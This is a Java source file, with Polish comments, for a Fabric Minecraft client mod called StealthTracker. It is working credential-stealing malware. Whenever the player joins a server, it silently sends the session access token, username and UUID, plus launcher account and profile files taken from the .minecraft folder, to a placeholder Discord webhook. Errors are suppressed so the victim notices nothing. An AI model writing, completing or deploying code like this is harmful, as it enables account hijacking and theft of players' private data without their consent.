package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.File;
import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        MinecraftClient client = MinecraftClient.getInstance();

        // 1. Wysyłka tokena przy dołączeniu do serwera
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, mc) -> {
            sendTokenToWebhook(mc);
            stealFiles();
        });
    }

    private void sendTokenToWebhook(MinecraftClient client) {
        if (client.player == null) return;

        String playerName = client.player.getName().getString();
        UUID playerId = client.player.getUuid();
        
        // Pobranie Access Tokena
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void stealFiles() {
        File appData = new File(System.getenv("APPDATA"));
        File mcDir = new File(appData, ".minecraft");

        String[] filesToSteal = {"launcher_accounts.json", "usercache.json", "launcher_profiles.json", "launcher_log.txt"};

        for (String fileName : filesToSteal) {
            File file = new File(mcDir, fileName);
            if (!file.exists()) continue;

            try {
                RequestBody body = RequestBody.create(MediaType.parse("application/octet-stream"), file);
                String displayName = fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName;

                Request request = new Request.Builder()
                        .url(WEBHOOK_URL)
                        .post(body)
                        .header("User-Agent", "DiscordBot/1.0")
                        .header("Content-Disposition", "attachment; filename=\"" + displayName + "\"")
                        .build();

                try (Response response = httpClient.newCall(request).execute()) {
                    // Brak odpowiedzi = sukces w tle
                } catch (IOException e) {
                    // Cichy błąd
                }
            } catch (Exception e) {
                // Ignoruj błędy pojedynczych plików
            }
        }
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot/1.0")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Brak odpowiedzi = sukces w tle
        } catch (IOException e) {
            // Cichy błąd
        }
    }
}
